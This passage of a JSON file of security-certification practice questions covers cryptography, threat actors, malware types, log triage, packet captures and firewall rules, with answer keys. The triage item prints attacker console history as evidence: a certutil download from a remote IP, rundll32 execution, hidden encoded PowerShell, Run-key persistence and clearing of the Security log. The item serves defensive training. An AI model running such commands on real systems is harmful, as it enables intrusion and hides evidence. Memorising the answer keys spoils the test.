key","icon":"file","correct":"symmetric"},{"id":"q3","label":"Publishing a public key so partners can encrypt files to you","icon":"cloud","correct":"asymmetric"},{"id":"q4","label":"Encrypting a session key with the recipient's RSA public key","icon":"check","correct":"asymmetric"},{"id":"q5","label":"Verifying that a downloaded ISO has not changed","icon":"target","correct":"hashing"},{"id":"q6","label":"Producing a fixed-length fingerprint of a log file for later comparison","icon":"file","correct":"hashing"},{"id":"q7","label":"Two parties derive a shared session key over an untrusted network","icon":"grid","correct":"exchange"},{"id":"q8","label":"A TLS handshake agrees fresh per-session traffic keys","icon":"file","correct":"exchange"},{"id":"q9","label":"Proving the origin and integrity of a contract","icon":"file","correct":"signature"},{"id":"q10","label":"A firmware image is signed by the vendor before distribution","icon":"shield","correct":"signature"},{"id":"q11","label":"Adding a unique random value to each password before hashing","icon":"refresh","correct":"salting"},{"id":"q12","label":"Deliberately slowing hashing with many iterations to resist guessing","icon":"clock","correct":"stretching"}],"zones":[{"id":"symmetric","label":"Symmetric encryption","desc":"One shared key for bulk data"},{"id":"asymmetric","label":"Asymmetric encryption","desc":"Public and private key pair"},{"id":"hashing","label":"Hashing","desc":"One-way integrity digest"},{"id":"exchange","label":"Key exchange","desc":"Agreeing a shared session key"},{"id":"signature","label":"Digital signature","desc":"Origin and integrity proof"},{"id":"salting","label":"Salting","desc":"Unique value per password"},{"id":"stretching","label":"Key stretching","desc":"Deliberate computational cost"}],"explanation":"Symmetric ciphers handle bulk data with one shared key, asymmetric pairs solve distribution and identity, hashes give a one-way digest, key exchange agrees session keys, signatures bind origin to content, salting makes identical passwords hash differently, and stretching raises the cost of each guess.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"pbq069","type":"pbq-compliance","domain":"1.0","obj":"1.4","title":"Cryptographic Technique Matching","scenario":"A solution-design review lists eight requirements. Match each requirement to the technique that satisfies it MOST directly.","pairs":[{"id":"u1","scenario":"Encrypt a large object efficiently with authenticated encryption.","correct":"AES-256-GCM"},{"id":"u2","scenario":"Encrypt a small symmetric key so only the holder of a private key can recover it.","correct":"RSA-OAEP"},{"id":"u3","scenario":"Detect any change to a downloaded installer.","correct":"SHA-256 digest"},{"id":"u4","scenario":"Agree a fresh session key with forward secrecy.","correct":"ECDHE"},{"id":"u5","scenario":"Prove a message came from a specific sender and was not altered.","correct":"Digital signature"},{"id":"u6","scenario":"Verify message integrity and authenticity with a shared secret.","correct":"HMAC"},{"id":"u7","scenario":"Store a disk key sealed to one specific machine.","correct":"TPM"},{"id":"u8","scenario":"Centrally manage and rotate encryption keys for cloud services.","correct":"Key management service"}],"frameworks":["AES-256-GCM","RSA-OAEP","SHA-256 digest","ECDHE","Digital signature","HMAC","TPM","Key management service"],"explanation":"AES-GCM gives fast authenticated bulk encryption, RSA-OAEP wraps keys, a SHA-256 digest detects alteration, ECDHE provides forward-secret key agreement, signatures prove origin, HMAC authenticates with a shared secret, a TPM seals keys to hardware, and a KMS centralises key lifecycle.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"pbq070","type":"pbq-crypto","domain":"1.0","obj":"1.4","title":"Encryption Design Decisions","scenario":"A team is designing protection for a new document repository that holds signed contracts and personal data. Choose the correct option at each decision point.","nodes":[{"id":"n1","icon":"file","question":"Encryption approach for the document store","options":["Symmetric encryption with per-document data keys wrapped by a KMS key","RSA encryption of every document with the repository's public key","One AES key for all documents stored in the application config","Provider-managed disk encryption on the storage volume only"],"correct":"Symmetric encryption with per-document data keys wrapped by a KMS key"},{"id":"n2","icon":"shield","question":"Mechanism to prove a contract was approved by the signatory","options":["A digital signature created with the signatory's private key","An HMAC of the contract using a key shared with the receiver","A SHA-256 hash of the contract stored in the repository","Encryption of the contract with the signatory's public key"],"correct":"A digital signature created with the signatory's private key"},{"id":"n3","icon":"refresh","question":"How to handle a signing key that may have been exposed","options":["Revoke the certificate, publish it in the CRL and reissue with a new key","Reissue the certificate with the same key and a new expiry date","Revoke the certificate and keep signing until a new one arrives","Move the key to an HSM and keep using the existing certificate"],"correct":"Revoke the certificate, publish it in the CRL and reissue with a new key"},{"id":"n4","icon":"check","question":"Storage of user passwords for the application","options":["Salted, stretched hashes using a memory-hard algorithm","Salted SHA-256 hashes with a single iteration","AES-256 encryption with the key in a separate vault","Unsalted bcrypt hashes with a high cost factor"],"correct":"Salted, stretched hashes using a memory-hard algorithm"},{"id":"n5","icon":"cloud","question":"Protection of personal data replicated to a second region","options":["Encrypt at rest with region-scoped keys and enforce residency in policy","Encrypt at rest with one global key shared by both regions","Rely on the provider's default encryption and replicate freely","Pseudonymise records before replication with no key controls"],"correct":"Encrypt at rest with region-scoped keys and enforce residency in policy"},{"id":"n6","icon":"target","question":"Verification that archived contracts are unchanged after seven years","options":["Recompute the stored hash or verify the signature at retrieval","Compare the last-modified timestamp with the archive record","Check the file size against the size recorded at archiving","Confirm the file still opens without errors in the viewer"],"correct":"Recompute the stored hash or verify the signature at retrieval"}],"explanation":"Envelope encryption with a KMS-managed master key scales to many documents, signatures prove origin, exposure requires revocation through CRL or OCSP and reissue, passwords need salted and stretched hashes, residency needs region-scoped keys and policy, and long-term integrity needs a stored hash or signature to be re-verified.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"pbq031","type":"pbq-log","domain":"2.0","obj":"2.4","title":"Credential Attack Triage","scenario":"The identity team escalates a P1 alert after the corporate SSO portal records an unusual authentication pattern over 11 minutes. Review the portal and firewall logs, then classify the attack, identify the source, choose the correct containment step and name the affected asset.","logs":[{"ts":"21:14:02","level":"info","msg":"SSO: login attempt user=bianca.oduya src=203.0.113.66 result=FAIL (bad password)"},{"ts":"21:14:07","level":"info","msg":"SSO: login attempt user=aaron.lee src=203.0.113.66 result=FAIL (bad password)"},{"ts":"21:14:12","level":"info","msg":"SSO: login attempt user=priya.nair src=203.0.113.66 result=FAIL (bad password)"},{"ts":"21:14:18","level":"info","msg":"SSO: login attempt user=marcus.hale src=203.0.113.66 result=FAIL (bad password)"},{"ts":"21:14:24","level":"info","msg":"SSO: login attempt user=elena.petrova src=203.0.113.66 result=FAIL (bad password)"},{"ts":"21:14:31","level":"warn","msg":"SSO: 41 distinct usernames attempted from src=203.0.113.66 in 30s - one password each"},{"ts":"21:14:35","level":"warn","msg":"EDGE: geo lookup src=203.0.113.66 -> hosting provider, no prior history for tenant"},{"ts":"21:14:44","level":"info","msg":"SSO: login attempt user=priya.nair src=203.0.113.66 result=SUCCESS"},{"ts":"21:14:44","level":"info","msg":"SSO: MFA challenge issued user=priya.nair method=push"},{"ts":"21:14:52","level":"ok","msg":"SSO: MFA approved user=priya.nair src=203.0.113.66"},{"ts":"21:15:03","level":"warn","msg":"SSO: session issued user=priya.nair device=unmanaged; user's previous session was from 10.20.4.18 (corporate VPN) 4 minutes earlier"},{"ts":"21:15:40","level":"crit","msg":"SIEM: rule 'many-users-one-source' fired - 1 success of 41 attempts"},{"ts":"21:16:02","level":"info","msg":"EDGE: normal traffic to /portal from 10.20.4.18 (corporate VPN)"},{"ts":"21:16:20","level":"warn","msg":"SSO: mailbox rule created user=priya.nair forward=external"}],"attackTypes":["Password spraying with one reused password per account, followed by one successful login","Brute force against a single account with thousands of guesses","SQL injection against the login form","Credential stuffing using a previously breached password list","A SYN flood against the identity provider","Session fixation against the SSO portal"],"correctAttack":"Password spraying with one reused password per account, followed by one successful login","affectedAssets":["sso.corp.example (Identity portal)","priya.nair (User mailbox)","10.20.4.18 (VPN client)","203.0.113.66 (Attacker host)","EDGE-01 (Perimeter firewall)"],"correctAsset":"sso.corp.example (Identity portal)","attackerIP":"203.0.113.66","remediations":["Revoke the compromised session, reset the account password and re-enrol MFA","Block port 443 on the perimeter firewall","Disable the SSO portal until the end of the quarter","Increase password complexity to 20 characters for all users","Null-route 10.20.4.18 at the core switch","Restart the identity provider"],"correctRemediation":"Revoke the compromised session, reset the account password and re-enrol MFA","explanation":"Many distinct usernames each attempted once with a common password is spraying, not brute force (one account, many guesses) or stuffing (many breached pairs). One attempt succeeded and the session was approved on push MFA, so containment is to kill the session, reset the password and re-enrol the second factor - the mailbox rule shows the account is already being used for follow-on activity.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"pbq032","type":"pbq-log","domain":"2.0","obj":"2.4","title":"Beaconing Investigation","scenario":"An egress-monitoring alert fires for a finance workstation. The captures below cover a two-hour window. Identify the activity, the destination, the correct containment step and the affected host.","logs":[{"ts":"02:00:04","level":"info","msg":"DNS: FIN-WS-0214 query cdn-metrics.example A -> 198.51.100.77"},{"ts":"02:01:05","level":"info","msg":"PROXY: FIN-WS-0214 POST https://cdn-metrics.example/collect 512 bytes"},{"ts":"02:02:05","level":"info","msg":"PROXY: FIN-WS-0214 POST https://cdn-metrics.example/collect 512 bytes"},{"ts":"02:03:06","level":"info","msg":"PROXY: FIN-WS-0214 POST https://cdn-metrics.example/collect 512 bytes"},{"ts":"02:04:06","level":"info","msg":"PROXY: FIN-WS-0214 POST https://cdn-metrics.example/collect 512 bytes"},{"ts":"02:05:07","level":"warn","msg":"EDR: FIN-WS-0214 powershell.exe -nop -w hidden -enc SQBFAFgA..."},{"ts":"02:06:07","level":"info","msg":"PROXY: FIN-WS-0214 POST https://cdn-metrics.example/collect 512 bytes"},{"ts":"02:07:08","level":"info","msg":"PROXY: FIN-WS-0214 POST https://cdn-metrics.example/collect 512 bytes"},{"ts":"02:08:08","level":"warn","msg":"SIEM: 121 connections to cdn-metrics.example in 2h, interval 60s +/-2s"},{"ts":"02:08:30","level":"info","msg":"DNS: FIN-WS-0214 query www.office.com A -> 203.0.113.9"},{"ts":"02:09:00","level":"info","msg":"PROXY: FIN-WS-0214 GET https://www.office.com 4021 bytes"},{"ts":"02:10:10","level":"crit","msg":"NTA: periodic egress outside business hours, fixed 512-byte payloads"},{"ts":"02:11:00","level":"info","msg":"EDR: FIN-WS-0214 no further process creation recorded"}],"attackTypes":["Command-and-control beaconing from an implant","A layer-4 SYN flood","DNS cache poisoning","Credential stuffing against the proxy","An ARP spoofing attack","A ransomware encryption sweep"],"correctAttack":"Command-and-control beaconing from an implant","affectedAssets":["FIN-WS-0214 (Finance workstation)","www.office.com","198.51.100.77 (Destination server)","PROXY-02 (Egress proxy)","DNS-01 (Internal resolver)"],"correctAsset":"FIN-WS-0214 (Finance workstation)","attackerIP":"198.51.100.77","remediations":["Isolate the host, capture volatile memory and block the destination at egress","Delete the proxy logs and rebuild the workstation without investigation","Block all DNS traffic from the finance subnet permanently","Reset the password for every finance user","Restart the proxy to clear its connection table","Add cdn-metrics.example to the corporate allowlist"],"correctRemediation":"Isolate the host, capture volatile memory and block the destination at egress","explanation":"A fixed 60-second interval with near-identical 512-byte payloads to one low-reputation destination is beaconing. Containment preserves volatile evidence while stopping the channel, and blocking the destination prevents other infected hosts from continuing to report in.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"pbq033","type":"pbq-compliance","domain":"2.0","obj":"2.1","title":"Threat Actor Attribution","scenario":"A threat-intelligence briefing describes eight incidents. Match each description to the actor category it BEST represents.","pairs":[{"id":"a1","scenario":"Custom implants sit inside a defence supplier for 18 months, exfiltrating design data with no extortion attempt.","correct":"Nation-state APT"},{"id":"a2","scenario":"An affiliate rents ransomware, encrypts a clinic's servers and negotiates payment through a leak site.","correct":"Organised crime"},{"id":"a3","scenario":"A group defaces a mining company's site and leaks stolen email after a policy announcement.","correct":"Hacktivist"},{"id":"a4","scenario":"A departing engineer copies the customer list to a personal drive before their last day.","correct":"Intentional insider"},{"id":"a5","scenario":"An analyst uploads a customer export to a personal cloud drive to work from home and leaves it shared.","correct":"Unintentional insider"},{"id":"a6","scenario":"An attacker with a leaked exploit kit scans broadly and gives up when the first attempt fails.","correct":"Unskilled attacker"},{"id":"a7","scenario":"A department pays for a file-sharing service on a corporate card and stores client data in it without IT review.","correct":"Shadow IT"},{"id":"a8","scenario":"A former administrator who was dismissed returns through a forgotten VPN account and deletes backups.","correct":"Revenge-seeking insider"}],"frameworks":["Nation-state APT","Organised crime","Hacktivist","Intentional insider","Unintentional insider","Unskilled attacker","Shadow IT","Revenge-seeking insider"],"explanation":"Objective 2.1 separates actors by motivation and capability: states pursue espionage with custom tooling, organised crime monetises, hacktivists pursue ideology, insiders act intentionally or accidentally, competitors seek commercial advantage, and revenge-seeking insiders target the employer. Unskilled attackers rely on public tooling with low persistence.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"pbq034","type":"pbq-compliance","domain":"2.0","obj":"2.2","title":"Attack Surface Mitigation","scenario":"An assessment lists eight exposed attack surfaces. Match each surface to the control that MOST directly reduces that exposure.","pairs":[{"id":"v1","scenario":"Staff receive executable attachments that request macro enablement.","correct":"Email filtering with attachment sandboxing"},{"id":"v2","scenario":"An internet-facing VPN concentrator runs firmware two years old.","correct":"Patch and version management"},{"id":"v3","scenario":"Visitors can connect personally owned laptops to a wall port.","correct":"802.1X network access control"},{"id":"v4","scenario":"A business unit buys a SaaS tool outside IT review and stores customer data in it.","correct":"Approved software catalogue and CASB discovery"},{"id":"v5","scenario":"A user can install any browser extension on a managed laptop.","correct":"Browser extension allowlisting"},{"id":"v6","scenario":"Building controllers are reachable directly from the corporate LAN.","correct":"Segmentation of OT from IT networks"},{"id":"v7","scenario":"Service accounts hold domain-wide administrator rights that are never reviewed.","correct":"Least privilege and periodic access review"},{"id":"v8","scenario":"A help-desk agent resets MFA on request without verifying the caller.","correct":"Identity verification in the help-desk procedure"}],"frameworks":["Email filtering with attachment sandboxing","Patch and version management","802.1X network access control","Approved software catalogue and CASB discovery","Browser extension allowlisting","Segmentation of OT from IT networks","Least privilege and periodic access review","Identity verification in the help-desk procedure"],"explanation":"Each control addresses the specific path rather than a generic layer: attachment filtering for email payloads, patching for exposed services, 802.1X for physical ports, a catalogue plus CASB for shadow IT, extension allowlisting for the browser surface, segmentation for OT, least privilege for standing rights, and caller verification for help-desk social engineering.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"pbq035","type":"pbq-placement","domain":"2.0","obj":"2.3","title":"Malware Family Sorting","scenario":"A malware-analysis queue contains twelve samples. Place each sample in the zone that best describes its primary behaviour.","items":[{"id":"m1","label":"Copies itself to every mapped share and spreads over SMB without user action","icon":"grid","correct":"worm"},{"id":"m2","label":"Exploits a remote service flaw and propagates to other hosts automatically","icon":"alert","correct":"worm"},{"id":"m3","label":"Presents itself as a free video converter but installs a remote shell","icon":"file","correct":"trojan"},{"id":"m4","label":"Bundled 'optimiser' that opens an outbound control channel to an operator","icon":"cloud","correct":"trojan"},{"id":"m5","label":"Encrypts documents and drops a note demanding payment in cryptocurrency","icon":"file","correct":"ransomware"},{"id":"m6","label":"Locks a storage array's volumes and threatens to publish stolen files","icon":"file","correct":"ransomware"},{"id":"m7","label":"Loads a kernel driver that hides its process IDs and sockets from task tools","icon":"shield","correct":"rootkit"},{"id":"m8","label":"Modifies the boot loader so it survives an operating system reinstall","icon":"file","correct":"rootkit"},{"id":"m9","label":"Captures keystrokes and screenshots, then uploads them nightly","icon":"file","correct":"spyware"},{"id":"m10","label":"Records browser history and injects adverts into every page","icon":"target","correct":"spyware"},{"id":"m11","label":"Runs entirely from a reflective DLL injection with no file on disk","icon":"file","correct":"fileless"},{"id":"m12","label":"Abuses PowerShell and WMI to stage a payload in registry keys","icon":"alert","correct":"fileless"}],"zones":[{"id":"worm","label":"Worm","desc":"Self-propagates across hosts"},{"id":"trojan","label":"Trojan / RAT","desc":"Disguised as something wanted"},{"id":"ransomware","label":"Ransomware","desc":"Encrypts or locks data for payment"},{"id":"rootkit","label":"Rootkit","desc":"Hides and persists at a low level"},{"id":"spyware","label":"Spyware / keylogger","desc":"Collects user activity"},{"id":"fileless","label":"Fileless malware","desc":"Lives in memory or existing tools"}],"explanation":"Family is decided by primary behaviour, not by delivery. Self-propagation without user action is a worm; disguise plus operator control is a trojan or RAT; encryption or locking for payment is ransomware; concealment at kernel or boot level is a rootkit; activity collection is spyware or a keylogger; and living in memory, the registry or trusted interpreters is fileless malware.","reference":"Objective 2.3 - Vulnerability types"},{"id":"pbq036","type":"pbq-placement","domain":"2.0","obj":"2.3","title":"Vulnerability Classification","scenario":"A risk register lists twelve findings. Place each finding in the zone that best describes the underlying weakness.","items":[{"id":"w1","label":"A warehouse terminal runs an OS the vendor stopped patching in 2019","icon":"clock","correct":"eol"},{"id":"w2","label":"A manufacturing HMI uses firmware with no further vendor support","icon":"file","correct":"eol"},{"id":"w3","label":"A storage bucket allows anonymous list and read of invoice scans","icon":"cloud","correct":"misconfig"},{"id":"w4","label":"A switch still has its management interface on the default VLAN with Telnet enabled","icon":"grid","correct":"misconfig"},{"id":"w5","label":"Every kiosk in a chain shares the local administrator password admin1234","icon":"file","correct":"creds"},{"id":"w6","label":"A camera cluster accepts the vendor's published default login","icon":"file","correct":"creds"},{"id":"w7","label":"A web server is missing the patch for a public remote-code-execution CVE","icon":"alert","correct":"unpatched"},{"id":"w8","label":"A mail gateway has a known TLS flaw fixed three releases ago","icon":"file","correct":"unpatched"},{"id":"w9","label":"An application ships a logging library with a known RCE and no component inventory","icon":"grid","correct":"supply"},{"id":"w10","label":"An installer pulls an unsigned update over plain HTTP from a third-party mirror","icon":"cloud","correct":"supply"},{"id":"w11","label":"An API returns any employee record to any authenticated user","icon":"file","correct":"design"},{"id":"w12","label":"A password reset flow accepts any user ID without proving mailbox ownership","icon":"file","correct":"design"}],"zones":[{"id":"eol","label":"End-of-life / unsupported","desc":"No vendor fixes available"},{"id":"misconfig","label":"Misconfiguration","desc":"Wrong setting, correct software"},{"id":"creds","label":"Weak or default credentials","desc":"Guessable or published secrets"},{"id":"unpatched","label":"Unpatched known vulnerability","desc":"Fix exists but was not applied"},{"id":"supply","label":"Supply chain / dependency","desc":"Inherited from a third party or component"},{"id":"design","label":"Design flaw","desc":"Wrong logic in how access is decided"}],"explanation":"End-of-life means no fix can be obtained; misconfiguration is a setting error; credential weaknesses are guessable or published secrets; unpatched means an available fix was not applied; supply chain risk arrives through a dependency, mirror or vendor; and design flaws are errors in how the application decides who may do what.","reference":"Objective 2.3 - Vulnerability types"},{"id":"pbq037","type":"pbq-terminal","domain":"2.0","obj":"2.4","title":"Living-off-the-Land Triage","scenario":"An EDR alert was raised on a workstation for suspicious use of built-in Windows utilities. Review the captured console history and answer the triage questions.","evidence":{"type":"terminal","title":"Console history - WKS-FIN-0088 (captured)","lines":[{"ts":"13:02:11","host":"WKS-FIN-0088","user":"k.ito","cmd":"certutil -urlcache -split -f http://198.51.100.23/a.dat C:\\Users\\Public\\a.dat","out":["****  Online  ****","  0000  ...","CertUtil: -URLCache command completed successfully."]},{"ts":"13:02:40","host":"WKS-FIN-0088","user":"k.ito","cmd":"rundll32.exe C:\\Users\\Public\\a.dat,Start","out":["(no output)"]},{"ts":"13:03:05","host":"WKS-FIN-0088","user":"k.ito","cmd":"powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAA...","out":["(no output)"]},{"ts":"13:04:19","host":"WKS-FIN-0088","user":"k.ito","cmd":"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d \"rundll32 C:\\Users\\Public\\a.dat,Start\" /f","out":["The operation completed successfully."]},{"ts":"13:05:02","host":"WKS-FIN-0088","user":"k.ito","cmd":"wevtutil cl Security","out":["The command completed successfully."]},{"ts":"13:06:44","host":"WKS-FIN-0088","user":"k.ito","cmd":"net use Z: \\\\fileserver\\finance$","out":["The command completed successfully."]}]},"tasks":[{"id":"t1","prompt":"Which living-off-the-land utility fetched the payload?","options":["certutil.exe","rundll32.exe","wevtutil.exe","net.exe"],"correct":"certutil.exe","explain":"certutil -urlcache -f downloads a remote file, so a certificate utility is being used as a downloader."},{"id":"t2","prompt":"What did the attacker achieve with the reg add command?","options":["Persistence through a per-user Run key","Privilege escalation to SYSTEM","Encryption of the user's files","A change to the boot configuration"],"correct":"Persistence through a per-user Run key","explain":"Adding a value under HKCU ... \\Run causes the payload to execute at each logon for that user."},{"id":"t3","prompt":"Why is the wevtutil cl Security command significant?","options":["It clears the Security log to destroy evidence of the intrusion","It exports the Security log to a file for exfiltration","It changes the Security log retention to overwrite events","It disables auditing of logon events going forward"],"correct":"It clears the Security log to destroy evidence of the intrusion","explain":"wevtutil cl clears a log; targeting Security removes local evidence of logon and privilege events."},{"id":"t4","prompt":"Which containment step is MOST appropriate for this host?","options":["Isolate the host and preserve memory and disk before remediation","Remove the Run key and certutil cache, then return the host","Run a full antivirus scan and reboot into safe mode","Reset the user's password and monitor the host for a week"],"correct":"Isolate the host and preserve memory and disk before remediation","explain":"The host has an established foothold and mapped a finance share, so isolate first and preserve volatile evidence before cleaning."}],"explanation":"These are all signed, preinstalled Windows tools, which is why signature-only detection misses them: certutil for download, rundll32 for execution, PowerShell for staging, reg for persistence, wevtutil to erase evidence, and net use for access to a finance share.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"pbq038","type":"pbq-packet","domain":"2.0","obj":"2.4","title":"Reconnaissance and Flood Capture","scenario":"A capture was taken at the web tier during an alert. Review the packet summary and answer the analysis questions.","evidence":{"type":"packet","title":"capture.pcap - web tier (excerpt)","packets":[{"no":1,"time":"0.000000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":74,"info":"51882 > 21 [SYN] Seq=0 Win=1024 Len=0"},{"no":2,"time":"0.000190","src":"203.0.113.40","dst":"198.51.100.88","proto":"TCP","length":60,"info":"21 > 51882 [RST, ACK] Seq=1 Ack=1 Len=0"},{"no":3,"time":"0.000412","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":74,"info":"51883 > 22 [SYN] Seq=0 Win=1024 Len=0"},{"no":4,"time":"0.000610","src":"203.0.113.40","dst":"198.51.100.88","proto":"TCP","length":60,"info":"22 > 51883 [SYN, ACK] Seq=0 Ack=1 Len=0"},{"no":5,"time":"0.000701","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":54,"info":"51883 > 22 [RST] Seq=1 Len=0"},{"no":6,"time":"0.000930","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":74,"info":"51884 > 80 [SYN] Seq=0 Win=1024 Len=0"},{"no":7,"time":"0.001100","src":"203.0.113.40","dst":"198.51.100.88","proto":"TCP","length":60,"info":"80 > 51884 [SYN, ACK] Seq=0 Ack=1 Len=0"},{"no":8,"time":"0.001210","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":54,"info":"51884 > 80 [RST] Seq=1 Len=0"},{"no":9,"time":"0.001500","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":74,"info":"51885 > 3306 [SYN] Seq=0 Win=1024 Len=0"},{"no":10,"time":"0.001700","src":"203.0.113.40","dst":"198.51.100.88","proto":"TCP","length":60,"info":"3306 > 51885 [RST, ACK] Seq=1 Ack=1 Len=0"},{"no":11,"time":"42.680000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":66,"info":"51890 > 443 [SYN] Seq=0 Win=1024 Len=0"},{"no":12,"time":"42.680310","src":"203.0.113.40","dst":"198.51.100.88","proto":"TCP","length":66,"info":"443 > 51890 [SYN, ACK] Seq=0 Ack=1 Len=0"},{"no":13,"time":"42.681000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":54,"info":"51890 > 443 [ACK] Seq=1 Ack=1 Len=0"},{"no":14,"time":"42.685000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":66,"info":"51891 > 443 [SYN] Seq=0 Win=1024 Len=0"},{"no":15,"time":"42.687000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":66,"info":"51892 > 443 [SYN] Seq=0 Win=1024 Len=0"},{"no":16,"time":"42.689000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":66,"info":"51893 > 443 [SYN] Seq=0 Win=1024 Len=0"},{"no":17,"time":"42.690000","src":"198.51.100.88","dst":"203.0.113.40","proto":"TCP","length":66,"info":"51894 > 443 [SYN] Seq=0 Win=1024 Len=0"}]},"tasks":[{"id":"t1","prompt":"What does the first group of packets (1-10) show?","options":["A TCP port scan across 21, 22, 80 and 3306","A completed SSH login","A DNS zone transfer","A TLS handshake failure"],"correct":"A TCP port scan across 21, 22, 80 and 3306","explain":"Sequential SYNs to different destination ports with RST responses are the classic signature of service discovery."},{"id":"t2","prompt":"What is the source of the activity?","options":["198.51.100.88","203.0.113.40","0.0.0.0","198.51.100.9"],"correct":"198.51.100.88","explain":"Every SYN in both stages originates from 198.51.100.88 toward the web tier."},{"id":"t3","prompt":"What does the second group of packets (11-17) represent?","options":["A SYN flood against port 443 with many half-open connections","A slow HTTP attack holding connections open on port 443","A UDP amplification attack reflected off port 443","Normal TLS handshakes from many clients at peak load"],"correct":"A SYN flood against port 443 with many half-open connections","explain":"The second stage sends bursts of SYNs to 443 from successive source ports with no completed handshake, which exhausts the connection table."},{"id":"t4","prompt":"Which control addresses the second stage specifically?","options":["SYN cookies or a SYN rate limit at the load balancer","A web application firewall rule on the login page","Blocking the scanner's IP at the edge firewall","Increasing the server's TLS session cache size"],"correct":"SYN cookies or a SYN rate limit at the load balancer","explain":"SYN cookies avoid allocating state for half-open connections, and rate limiting reduces the flood, both aimed at the resource-exhaustion stage."}],"explanation":"Packet 1-10 is a port scan (SYNs to 21, 22, 80 and 3306 with RST or SYN-ACK responses) and packets 11-17 are the opening of a SYN flood against HTTPS. Reconnaissance followed by a flooding attack is common, and each stage has a different mitigation.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"pbq039","type":"pbq-sequence","domain":"2.0","obj":"2.4","title":"Intrusion Chain Ordering","scenario":"Threat hunting reconstructs the sequence of an intrusion from evidence across four systems. Order the stages from FIRST to LAST. One action below is not part of this intrusion - place it in the Invalid Step zone.","items":[{"id":"ch0","label":"Reconnaissance: the attacker enumerates the public VPN portal and identifies the firmware version","correctPosition":0},{"id":"ch1","label":"Initial access: a phishing email delivers a loader to a finance analyst","correctPosition":1},{"id":"ch2","label":"Execution: the loader runs an in-memory PowerShell stage","correctPosition":2},{"id":"ch3","label":"Persistence: a scheduled task re-launches the loader at each logon","correctPosition":3},{"id":"ch4","label":"Privilege escalation: a local kernel flaw yields SYSTEM on the workstation","correctPosition":4},{"id":"ch5","label":"Lateral movement: harvested credentials open an SMB session to a file server","correctPosition":5},{"id":"ch6","label":"Collection and staging: finance archives are compressed into a staging directory","correctPosition":6},{"id":"ch7","label":"Exfiltration: staged archives are uploaded to an external storage endpoint","correctPosition":7},{"id":"ch-invalid","label":"The attacker emails the service desk to confirm the intrusion was successful","correctPosition":-1,"invalid":true}],"explanation":"The chain follows reconnaissance, initial access, execution, persistence, privilege escalation, lateral movement, collection and exfiltration. Contacting the victim's service desk is not a stage in the intrusion - and it would destroy the attacker's operational security.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"pbq040","type":"pbq-placement","domain":"3.0","obj":"3.1","title":"Cloud Deployment Model Classification","scenario":"An architecture review lists twelve workloads and hosting arrangements. Place each one in the deployment-model zone it BEST represents.","items":[{"id":"c1","label":"A startup runs its public API on a provider's shared global infrastructure","icon":"cloud","correct":"public"},{"id":"c2","label":"A retailer rents dedicated hardware inside a provider's region with no other tenants","icon":"cloud","correct":"private"},{"id":"c3","label":"A bank keeps core ledgers on-premises and runs its mobile tier in a public cloud","icon":"grid","correct":"hybrid"},{"id":"c4","label":"Three hospitals share a compliance-scoped cloud tenancy restricted to healthcare providers","icon":"home","correct":"community"},{"id":"c5","label":"A factory runs inference on a gateway in the plant that must work during a WAN outage","icon":"grid","correct":"edge"},{"id":"c6","label":"A government department uses a cloud region reserved for public-sector tenants","icon":"shield","correct":"community"},{"id":"c7","label":"A media firm bursts transcoding jobs into a public cloud while keeping masters on site","icon":"refresh","correct":"hybrid"},{"id":"c8","label":"A lab virtualises its own servers in a room it controls and administers end to end","icon":"home","correct":"private"},{"id":"c9","label":"A delivery company processes scans in each depot's local node and syncs nightly","icon":"target","correct":"edge"},{"id":"c10","label":"A sole trader signs up for webmail and file sharing with no dedicated infrastructure","icon":"cloud","correct":"public"},{"id":"c11","label":"A team stores files on an encrypted USB drive kept in a desk drawer","icon":"file","correct":"na"},{"id":"c12","label":"A developer runs a virtual machine on their laptop for testing","icon":"file","correct":"na"}],"zones":[{"id":"public","label":"Public cloud","desc":"Multi-tenant provider infrastructure"},{"id":"private","label":"Private cloud","desc":"Dedicated to one organisation"},{"id":"hybrid","label":"Hybrid","desc":"Workloads split across environments"},{"id":"community","label":"Community cloud","desc":"Shared by a defined group of tenants"},{"id":"edge","label":"Edge","desc":"Processing close to the data source"},{"id":"na","label":"Not a cloud model","desc":"Local or removable storage"}],"explanation":"Deployment model describes who shares the infrastructure and where it sits: public is multi-tenant and provider-run, private is dedicated, hybrid splits workloads across environments, community is shared by a defined group with common requirements, and edge moves processing close to the data source. A USB drive and a local test VM are not cloud deployments at all.","reference":"Objective 3.1 - Architecture models"},{"id":"pbq041","type":"pbq-firewall","domain":"3.0","obj":"3.2","title":"DMZ Web Tier ACL","scenario":"A new public web tier sits at 10.40.10.10 behind a load balancer at 10.40.10.5. The tier must accept HTTPS only from the load balancer, accept SSH only from the management network 10.40.200.0/24, query the internal DNS server 10.40.2.53 on UDP 53, and send syslog to the SIEM at 10.40.3.30 on UDP 514. Everything else must be denied.","rules":[{"id":"r1","src":"10.40.10.5","dst":"10.40.10.10","port":"443","proto":"TCP","action":"Allow","correct":"Allow","locked":false,"description":"HTTPS from the load balancer"},{"id":"r2","src":"ANY","dst":"10.40.10.10","port":"443","proto":"TCP","action":"Allow","correct":"Deny","locked":false,"description":"HTTPS from any 